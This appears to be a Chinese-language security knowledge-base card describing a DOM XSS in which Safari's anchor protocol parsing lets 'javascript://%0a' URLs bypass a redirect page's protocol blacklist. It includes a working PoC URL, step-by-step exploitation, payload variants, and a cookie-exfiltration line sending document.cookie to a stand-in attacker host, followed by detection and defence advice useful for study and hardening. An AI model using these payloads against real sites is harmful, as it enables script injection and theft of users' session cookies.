---
id: web-generic-xss-safari-anchor-protocol-blacklist-bypass
title: 前端用 a.protocol 做协议黑名单校验：Safari 对 javascript://%0a 解析出空协议绕过黑名单，赋给 window.top.location 触发 DOM XSS
type: scenario
domain: web
path: web/generic/xss
technique: safari-anchor-protocol-blacklist-bypass
tags:
- xss
- dom-xss
- filter-bypass
- javascript-uri
- safari
- browser-quirk
- url-parser
- protocol-blacklist
- redirect
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1414
  verified_at: '2026-12-20T08:28:22+08:00'
  notes: 已对照原文与两张控制台截图核对：校验代码、a.protocol 解析差异（javascript://http:%0a 与 javascript://:%0a 返回 ":"）、最终 payload 与文章一致；原文未给出 Safari 版本号，不设 affected_versions；无 CVE。
url: /docs/web/generic/xss/web-generic-xss-safari-anchor-protocol-blacklist-bypass/
draft: false
kb_aliases:
- Safari 协议解析 XSS
- a.protocol 黑名单绕过
- javascript://%0a XSS
- 空协议绕过协议黑名单
- 协议黑名单绕过 DOM XSS
- redirect 参数 DOM XSS
- Safari URL parser bug XSS
---

## 一句话结论

「唤起 App 的跳转页」从查询参数取 `redirect`，先 `decodeURIComponent`，再用 `document.createElement('a').href` 取 `a.protocol` 做协议黑名单（`javascript:`/`vbscript:`/`http:`/`https:`/`data:`）校验，不在黑名单才执行 `window.top.location = redirect`；在 Safari 中 `javascript://` + `%0a` 形态的 URL 经 `a.protocol` 解析得到的是 `":"`/空协议而非 `javascript:`，因此通过黑名单，随后 `window.top.location` 把 `javascript:` URI 当脚本执行——`//` 开启的 JS 单行注释被换行终止，`alert(document.domain)` 在页面顶层源上下文运行，构成 DOM XSS。

## 原理

- **目标代码形态**（面向移动 App 的跳转页，原注释“App redirects only”，即只允许唤起自定义 App 协议）：

```javascript
var redirect = query.redirect;            // 来自 window.location.search
redirect = decodeURIComponent(redirect);
var parser = document.createElement('a');
parser.href = redirect;
var protocol = parser.protocol.toLowerCase();
if (['javascript:', 'vbscript:', 'http:', 'https:', 'data:'].indexOf(protocol) < 0) {
    window.top.location = redirect;       // 校验通过就按原值导航
}
```

- **校验是黑名单而非白名单**：`http:`/`https:`/`javascript:`/`vbscript:`/`data:` 被列为“不允许/不处理”，其余协议（自定义 App 协议）一律放行给 `window.top.location`。黑名单遗漏的任意协议值——包括解析异常产生的空协议/`":"`——都会通过检查。
- **Safari 的协议解析差异（绕过点）**：在 Safari 控制台用 `p = document.createElement("a"); p.href = url; return p.protocol` 逐条试验，`javascript:alert(1)`、`javascript://haha%0aalert(1)` 都正确返回 `"javascript:"`（会被黑名单拦住）；但 `javascript://http:%0aalert(document.domain)`、`javascript://:%0aalert(document.domain)` 返回的是 `":"`（协议名为空，只剩分隔冒号）。即 Safari 对 `javascript://` 后带冒号/编码换行（`%0a`）的 URL 不能按规范解析出 `javascript:` 协议，黑名单因此漏判（黑名单里没有空协议/`":"`）。
- **同一 URL 两套解析 → 黑名单失效**：校验环节用 `a.protocol` 的解析结果判断，导航环节却用原始字符串赋给 `window.top.location`，浏览器执行 `javascript:` 时按 JS 引擎语义处理其内容。`javascript:` 后的 `//` 在 JavaScript 里是单行注释，`%0a` 被 `decodeURIComponent`（或 URL 执行时的解码）还原为换行后注释结束，后面的 `alert(document.domain)` 成为有效语句执行。`window.top.location` 使脚本在顶层文档（页面自身源）执行，可读写该页面 DOM、Cookie（非 HttpOnly）、同源发起请求。
- **为什么参数要先 `decodeURIComponent`**：`location.search` 中是字面量 `%0a`，只有页面代码（或浏览器执行阶段）把它解码成真实换行，才能终止 `//` 注释；同时真实换行也正是触发 Safari 协议误解析的输入。
- **失败过的方向**：作者先尝试在 `toLowerCase()` 上做文章（找转小写后变形的 Unicode 字符）、用换行使协议与代码分隔等思路均未成功；最终不是在过滤器字符串上做手脚，而是利用 Safari 对 `javascript://` + 换行 URL 的解析 bug 让“校验看到的协议”与“最终执行的协议”不一致。
- **修复与回归**：供应商首次修复破坏了页面功能，之后又以“服务端返回跳转值”的方式修复；作者确认原始 payload 在后续两次改版中仍能生效（改为服务端数据后仍是同一校验/导航结构）。最终修复把 `':'` 与 `' '` 加入黑名单（这样解析出的 `":"` 和含空格的值也被拦）。

## 触发条件

- 前端从可控输入（如 `location.search` 的 `redirect`/跳转参数）取 URL，最终赋给 `window.top.location`、`location.href`、`location.assign` 等导航 sink。
- 校验方式为“解析出协议 + 黑名单排除”（如 `a.protocol`、`new URL(x).protocol` 后 `indexOf < 0`），且黑名单未覆盖空协议/`":"`；不是仅允许 http/https/站内路径的白名单。
- 受害者在 Safari（macOS/iOS；文章发布时最新版仍受影响）中访问构造的链接；Chrome/Firefox 等会把 `javascript://%0a...` 正常解析为 `javascript:`，不触发该绕过。
- 参数会被 URL 解码出真实换行（页面 `decodeURIComponent`，或执行阶段解码），使 `//` 注释能被换行终止。

## 利用步骤

1. 审阅跳转页脚本：找到读取跳转参数的代码、协议校验逻辑（解析 API、黑名单内容）和最终导航 sink（`window.top.location`/`location.href`）。
2. 确认参数是否被 `decodeURIComponent` 一类函数解码，以及是否先解码后校验、按原值导航。
3. 在 Safari 控制台用 `a` 元素复现协议解析：对候选 URL 调 `p.href = url; p.protocol`，找出返回非 `javascript:`（如 `":"`/空串）的 `javascript://` 形态。
4. 构造 `?redirect=javascript://%0aalert(document.domain)` 在 Safari 中访问，确认校验放行并在目标域弹窗。
5. 将 `alert(document.domain)` 换成读取 DOM/Cookie 或外带（`fetch`/`location='//attacker/?'+document.cookie`）验证实际影响。
6. 若遇补丁把 `':'`/空格加入黑名单，则需另找解析差异；文章称该版本下作者未找到绕过。

## PoC

```text
# 最终有效载荷（Safari，redirect 参数值做 URL 编码的换行）
https://target.example/redirect?redirect=javascript://%0aalert(document.domain)
```

```javascript
// 校验逻辑（还原）
var redirect = query.redirect;
redirect = decodeURIComponent(redirect);
var parser = document.createElement('a');
parser.href = redirect;
var protocol = parser.protocol.toLowerCase();
if (['javascript:', 'vbscript:', 'http:', 'https:', 'data:'].indexOf(protocol) < 0) {
    window.top.location = redirect;
}
```

```javascript
// Safari 控制台：a.protocol 解析差异复现
function b(url){ p = document.createElement("a"); p.href = url; return p.protocol; }
b("http://example.com")                            // "http:"
b("javascript:alert(1)")                           // "javascript:"（会被黑名单拦）
b("javascript://haha%0aalert(1)")                  // "javascript:"（会被黑名单拦）
b("javascript://http:%0aalert(document.domain)")   // ":"（黑名单漏判）
b("javascript://:%0aalert(document.domain)")       // ":"（黑名单漏判）
```

## 变体与关联

- 关联（同一 sink、无校验的基线形态）：`[[web-generic-xss-dom-js-scheme-navigation-sink]]`——查询参数直接流入 `location.href`/`form.action`；本卡是在存在协议黑名单的前提下，用 Safari 解析差异把黑名单穿透。
- 关联（不同绕过点）：`[[web-generic-xss-redirect-url-check-indexof-regex-bypass]]`（校验用 `indexOf("http")` 子串或未锚定正则时拼 `//http` 绕过）、`[[web-generic-xss-markdown-iframe-javascript-scheme-newline]]`（`javascript://%0a` 在 Markdown/iframe 场景绕简单字符串过滤）。
- 同族浏览器解析差异：`[[web-generic-xss-safari-special-char-hostname-reflection-xss]]`、`[[web-generic-cors-safari-backtick-hostname-parser-whitelist-bypass]]`、`[[web-generic-url-backslash-authority-whitelist-bypass-postmessage-leak]]`——都是“校验用一套解析/最终使用另一套解析”导致的白名单/黑名单失效。
- 变体：`javascript://%0a` 中的换行可按解码层数换成 `%250a`；`//` 注释也可用 `/**/` 等块注释构造（无换行需求时）；黑名单若补 `':'`、空格，仍需测试其他控制字符/编码形态。
- 回归提醒：该站点的三次修复说明“黑名单补字符”是脆弱的；补丁可能引入新变体，需对原 payload 和解析差异做回归测试。

## 检测与防御

- 检测：审计前端“可控参数 → `location`/`window.top.location`/`window.open`/`form.action`”数据流与协议校验实现；重点关注用 `a.protocol`/`URL.protocol` + 黑名单（`indexOf < 0` 放行）的写法及黑名单是否漏掉空协议、`":"`、空格。日志/WAF 侧关注跳转参数中的 `javascript:`、`javascript://`、`%0a`、`%250a` 组合。
- 防御（首选白名单）：只允许 `http:`/`https:` 或固定自定义 App 协议清单，其余一律拒绝；确需多协议时用白名单枚举而不是黑名单排除。
- 防御（消除解析差异）：校验与实际导航使用同一次解析结果——解析后拒绝不合格值，并把规范化后的 URL（而非用户原始字符串）赋给 location；拒绝协议/URL 中出现 `\n`、`\r`、`\t`、`%0a` 等控制字符；黑名单至少补上 `':'` 与空格（文章最终修复），但这只是权宜之计。
- 防御（兜底）：CSP `script-src` 不含 `unsafe-inline` 可降低 `javascript:` 导航的可执行性，但不能替代协议校验；修复时记录首次漏洞根因，避免补丁式修复再次回归。
